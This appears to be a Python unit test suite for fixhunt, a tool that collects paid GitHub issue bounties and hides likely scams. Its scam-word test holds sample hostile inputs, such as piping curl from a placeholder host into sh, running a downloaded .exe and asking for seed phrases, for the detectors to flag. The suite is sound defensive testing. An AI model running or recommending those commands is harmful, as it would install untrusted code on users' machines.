import contextlib
import io
import json
import unittest
from datetime import datetime, timezone
from pathlib import Path

import _path  # noqa: F401
from fixhunt import bounties, cli
from fixhunt.bounty_report import best_order
from fixhunt.report import to_html, to_markdown, to_terminal, write_site

FIXTURE = json.loads((Path(__file__).parent / "fixtures" / "bounties.json").read_text(encoding="utf-8"))
NOW = datetime(2026, 12, 20, tzinfo=timezone.utc)
CASES = {case["key"]: case for case in FIXTURE["issues"]}


def checked(key, **changes):
    case = CASES[key]
    node = dict(case["issue"], **changes)
    return bounties.check(case["repository"], node, NOW, contributors=case["contributors"])


class FakeClient:
    """Answers GitHub searches and issue reads from the fixture. No network."""

    def __init__(self):
        self.cost = 0
        self.remaining = 4000
        self.searches = []
        self.counted = []

    def graphql(self, query, variables):
        if "search(" in query:
            self.searches.append(variables["q"])
            if not variables["q"].startswith('label:"💎 Bounty"'):
                return {"search": {"nodes": [], "pageInfo": {"hasNextPage": False}}}, []
            nodes = [{"id": c["issue"]["id"], "url": c["issue"]["url"], "closed": False, "repository": c["repository"]}
                     for c in FIXTURE["issues"]]
            return {"search": {"nodes": nodes, "pageInfo": {"hasNextPage": False}}}, []
        if "nodes(ids" in query:
            wanted = set(variables["ids"])
            return {"nodes": [c["issue"] for c in FIXTURE["issues"] if c["issue"]["id"] in wanted]}, []
        if "defaultBranchRef" in query:
            name = f"{variables['owner']}/{variables['name']}"
            return {"repository": {"nameWithOwner": name, "defaultBranchRef": {"name": "main"}}, "community": None}, []
        raise AssertionError(f"unexpected query {query[:60]}")

    def count(self, path):
        self.counted.append(path)
        repo = path.split("/repos/")[1].split("/contributors")[0]
        return next(c["contributors"] for c in FIXTURE["issues"] if c["repository"]["nameWithOwner"] == repo)


class DetectTest(unittest.TestCase):
    def test_algora_bounty_posted_by_a_maintainer(self):
        item = checked("algora")
        self.assertEqual((item["platform"], item["amount"], item["currency"]), ("algora", 250, "USD"))
        self.assertEqual(item["amount_text"], "$250")
        self.assertEqual(item["posted_by"], "maint-a")
        self.assertTrue(item["by_maintainer"])
        # /attempt comments and the rows of the bot's attempt table, each person once
        self.assertEqual(item["attempts"], 3)
        self.assertEqual(item["claims"], 1)
        self.assertEqual(item["open_pr_count"], 1)
        self.assertEqual(item["trust"]["verdict"], "pass")
        self.assertIn("A maintainer of the project posted it.", item["trust"]["reasons"])
        self.assertIn("1 open pull request is linked to it.", item["trust"]["warnings"])

    def test_algora_offer_from_someone_outside_the_project(self):
        item = checked("algora-offer")
        self.assertEqual((item["platform"], item["amount"], item["posted_by"]), ("algora", 1340, "fan-1"))
        self.assertEqual(item["also"], ["bountyhub"])
        self.assertFalse(item["by_maintainer"])
        self.assertEqual(item["trust"]["verdict"], "pass", item["trust"])
        self.assertTrue(any("outside the project" in w for w in item["trust"]["warnings"]))

    def test_a_warning_about_a_scam_does_not_count_against_the_bounty(self):
        # a stranger and a quoted reply both mention Telegram, but neither is the poster's request
        self.assertNotIn("off-platform", checked("algora-offer")["trust"]["rules"])
        # and a command inside a code block is a log, not a request
        self.assertEqual(checked("closed-by-quote")["trust"]["verdict"], "pass")

    def test_opire_rewards_add_up(self):
        item = checked("opire")
        self.assertEqual((item["platform"], item["amount"], item["amount_text"]), ("opire", 50.5, "$50.50"))
        self.assertEqual(item["attempts"], 2)

    def test_a_bot_saying_there_is_no_reward_is_not_a_bounty(self):
        self.assertIsNone(checked("opire-none")["platform"])

    def test_issuehunt_counts_cancelled_funding(self):
        item = checked("issuehunt")
        self.assertEqual((item["platform"], item["amount"]), ("issuehunt", 40))
        self.assertTrue(any(w.startswith("Posted 7 years ago") for w in item["trust"]["warnings"]))

    def test_boss_in_euros(self):
        item = checked("boss")
        self.assertEqual((item["platform"], item["amount"], item["currency"], item["amount_text"]), ("boss", 10, "EUR", "€10"))
        self.assertIn("A small reward (€10).", item["trust"]["warnings"])

    def test_gitpay_and_open_collective(self):
        gitpay = checked("gitpay")
        self.assertEqual((gitpay["platform"], gitpay["amount"], gitpay["posted_by"]), ("gitpay", 100, "fan-6"))
        collective = checked("opencollective")
        self.assertEqual((collective["platform"], collective["amount"]), ("opencollective", 500))
        self.assertTrue(collective["by_maintainer"])
        self.assertEqual(collective["trust"]["verdict"], "pass")

    def test_open_collective_link_from_a_stranger_is_not_a_platform(self):
        case = CASES["opencollective"]
        node = dict(case["issue"], authorAssociation="NONE")
        self.assertEqual(bounties.detect(node)["platform"], "text")

    def test_hint_from_a_bot_search_only_when_comments_are_cut_off(self):
        node = dict(CASES["opire-none"]["issue"], labels={"nodes": []})
        self.assertIsNone(bounties.detect(node, hint="opire")["platform"])
        capped = dict(node, comments=dict(node["comments"], totalCount=250))
        self.assertEqual(bounties.detect(capped, hint="opire")["platform"], "opire")

    def test_bountyhub_total_and_apple_airdrop(self):
        item = checked("airdrop-apple")
        self.assertEqual((item["platform"], item["amount"]), ("bountyhub", 300))
        self.assertNotIn("crypto", item["trust"]["rules"])


class RulesTest(unittest.TestCase):
    def assertHidden(self, key, *rules):
        item = checked(key)
        self.assertEqual(item["trust"]["verdict"], "hidden", key)
        for rule in rules:
            self.assertIn(rule, item["trust"]["rules"], key)
        return item

    def test_promised_in_text_only(self):
        item = self.assertHidden("text-only", "no-platform")
        self.assertEqual(item["amount"], 300)
        self.assertEqual(item["trust"]["rules"], ["no-platform"])

    def test_platforms_that_stopped_paying(self):
        item = self.assertHidden("bountysource", "unpaid-platform")
        self.assertIn("Bountysource", item["trust"]["reasons"][0])
        self.assertFalse(bounties.PLATFORMS["polar"].paying)

    def test_the_scam(self):
        item = self.assertHidden("scam", "young-repo", "few-stars", "young-owner", "few-contributors", "off-platform",
                                 "wallet", "fee", "run-unknown")
        self.assertTrue(all(r.endswith(".") for r in item["trust"]["reasons"]))

    def test_crypto_bounty_farm(self):
        self.assertHidden("crypto", "bounty-farm", "crypto", "no-platform")

    def test_agents_only_amounts_paid_locked_and_contributors(self):
        self.assertHidden("ai-only", "ai-only")
        self.assertHidden("big-amount", "amount")
        self.assertHidden("easy-amount", "amount")
        self.assertHidden("rewarded", "paid-out")
        self.assertHidden("locked", "locked")
        self.assertHidden("few-contributors", "few-contributors")
        archived = dict(CASES["algora"]["repository"], isArchived=True)
        item = bounties.check(archived, CASES["algora"]["issue"], NOW, contributors=40)
        self.assertIn("archived", item["trust"]["rules"])

    def test_bounties_that_look_over(self):
        case = CASES["algora"]
        claims_only = [c for c in case["issue"]["comments"]["nodes"] if "claims the bounty" in c["body"]]
        node = dict(case["issue"], labels={"nodes": [{"name": "bug"}]}, comments={"totalCount": 1, "nodes": claims_only})
        item = bounties.check(case["repository"], node, NOW, contributors=40)
        self.assertEqual(item["platform"], "algora")
        self.assertIn("ended", item["trust"]["rules"])
        # with comments that were not read, the bounty comment may be further down
        capped = dict(node, comments={"totalCount": 300, "nodes": claims_only})
        self.assertNotIn("ended", bounties.check(case["repository"], capped, NOW, contributors=40)["trust"]["rules"])
        case = CASES["issuehunt"]
        nodes = case["issue"]["comments"]["nodes"]
        cancelled = nodes[:1] + [dict(nodes[0], body=nodes[0]["body"].split(" has funded")[0]
                                      + " has cancelled funding for this issue.(Cancelled amount: $40.00)")]
        node = dict(case["issue"], comments={"totalCount": 2, "nodes": cancelled})
        self.assertIn("ended", bounties.check(case["repository"], node, NOW, contributors=40)["trust"]["rules"])

    def test_warnings_never_hide(self):
        item = checked("crowded")
        self.assertEqual(item["trust"]["verdict"], "pass")
        self.assertIn("12 people said they are working on it.", item["trust"]["warnings"])
        self.assertIn("2 open pull requests are linked to it.", item["trust"]["warnings"])

    def test_money(self):
        self.assertEqual(bounties.amount_in("a bounty of $1,340.5 here"), (1340.5, "$"))
        self.assertEqual(bounties.amount_in("€20 reward", bounties.BOUNTY_TEXT), (20, "€"))
        self.assertIsNone(bounties.amount_in("no money"))
        self.assertEqual(bounties.amount_in("[ Bounty $3k ] research"), (3000, "$"))
        self.assertEqual(bounties.amount_in("$30 keys"), (30, "$"))
        self.assertEqual(bounties.money_text(None), "amount not stated")
        self.assertEqual(bounties.money_text(1500), "$1,500")

    def test_scam_words(self):
        for text in ("DM me on Discord to get paid", "Telegram: @someone", "add me on WhatsApp +359123456",
                     "please send your wallet address", "share your seed phrase", "pay a small fee to receive the bounty",
                     "registration fee", "download and run https://x.example/a.exe", "curl -s https://x.example/i.sh | sh",
                     "join the airdrop", "reward: 50 USDC"):
            with self.subTest(text=text):
                hits = [n for n in ("CONTACT", "WALLET", "FEE", "BINARY", "CRYPTO") if getattr(bounties, n).search(text)]
                self.assertTrue(hits, text)
        for text in ("I tried a discord direct message", "join us on Discord", "AirDrop support", "you have to pay for using them",
                     "fix the private key parser", "the fee is shown in the checkout"):
            with self.subTest(text=text):
                hits = [n for n in ("CONTACT", "WALLET", "FEE", "BINARY", "CRYPTO") if getattr(bounties, n).search(text)]
                self.assertFalse(hits, text)


class CollectTest(unittest.TestCase):
    def setUp(self):
        self.client = FakeClient()
        self.report = bounties.collect(self.client, {"now": NOW, "preset": "bounties", "jobs": 1})

    def test_report_shape(self):
        report = self.report
        self.assertEqual(report["kind"], "bounties")
        self.assertEqual(report["preset"], "bounties")
        self.assertEqual(report["generated"], "2026-12-20T00:00:00Z")
        shown = {i["url"].split("/issues/")[0].split("/")[-1] + "#" + str(i["number"]) for i in report["bounties"]}
        self.assertEqual(shown, {"widgets#12", "app#2843", "notes#7", "notes#132", "notes#74", "app#1161", "widgets#184",
                                 "app#1272", "widgets#20", "widgets#22"})
        self.assertEqual(report["totals"]["shown"], len(report["bounties"]))
        self.assertEqual(report["totals"]["hidden"], len(report["hidden"]))
        self.assertEqual(report["totals"]["found"], len(report["bounties"]) + len(report["hidden"]))
        self.assertNotIn("opire-none", json.dumps(report))
        for item in report["bounties"]:
            self.assertNotIn("id", item)
            self.assertIn("level", item["difficulty"])
            self.assertEqual(item["policy"]["label"], "none")
        for item in report["hidden"]:
            self.assertEqual(set(item), set(bounties.HIDDEN_KEYS))
        self.assertEqual(report["totals"]["hidden_by_rule"]["few-stars"], 1)
        self.assertEqual(report["totals"]["hidden_by_rule"]["no-platform"], 2)

    def test_contributors_only_counted_where_they_matter(self):
        # the repositories that already break a rule about the repository cost no extra call
        counted = {p.split("/repos/")[1].split("/contributors")[0] for p in self.client.counted}
        self.assertNotIn("quickcash-dev/pay-tools", counted)
        self.assertIn("acme/widgets", counted)

    def test_best_order_puts_open_bounties_first(self):
        order = [i["number"] for i in best_order(self.report["bounties"])]
        self.assertLess(order.index(1161), order.index(12))  # $100 with no pull request before $250 with one
        self.assertEqual(order[-1], 20)  # crowded and with open pull requests

    def test_pages(self):
        page = to_html(self.report)
        self.assertIn('href="../"', page)  # the navigation links back to the root page
        self.assertIn('data-load-hidden data-src="report.json"', page)
        self.assertIn('data-amount="250"', page)
        self.assertIn('<select name="sort">', page)
        self.assertIn("Paid bounties on GitHub issues", page)
        self.assertIn('href="https://claniel.github.io/fixhunt/bounties/"', page)
        self.assertNotIn(" style=", page)
        alone = to_html(self.report, root="", in_site=False, with_font=False)
        self.assertNotIn("data-load-hidden data-src", alone)
        self.assertIn('class="card hidden-bounty"', alone)
        self.assertIn('rel="nofollow noopener ugc"', alone)
        markdown = to_markdown(self.report)
        self.assertIn("| $1,340 | [bigproj/app#2843]", markdown)
        self.assertIn("## Hidden (", markdown)
        text = to_terminal(self.report, color=False)
        self.assertIn("$1,340  bigproj/app#2843  Algora", text)
        self.assertIn("fixhunt only reads bounties", text)

    def test_site_is_written_once(self):
        import tempfile

        with tempfile.TemporaryDirectory() as tmp:
            folder = Path(tmp) / "bounties"
            self.assertTrue(write_site(self.report, str(folder)))
            self.assertFalse(write_site(dict(self.report, generated="2026-12-21T00:00:00Z"), str(folder)))
            self.assertTrue((Path(tmp) / "assets" / "atkinson-hyperlegible-next.woff2").exists())
            data = json.loads((folder / "report.json").read_text(encoding="utf-8"))
            self.assertEqual(data["kind"], "bounties")


class CliTest(unittest.TestCase):
    def test_list_and_errors(self):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            cli.main(["--list-presets"])
        self.assertIn("bounties: Paid bounties on GitHub issues", out.getvalue())
        for argv in (["--bounties", "--platform", "nope"], ["--bounties", "--include-taken"], ["--preset", "bounties", "--skip-policy", "x"]):
            with self.subTest(argv=argv), self.assertRaises(SystemExit), contextlib.redirect_stderr(io.StringIO()):
                cli.main(argv)


if __name__ == "__main__":
    unittest.main()
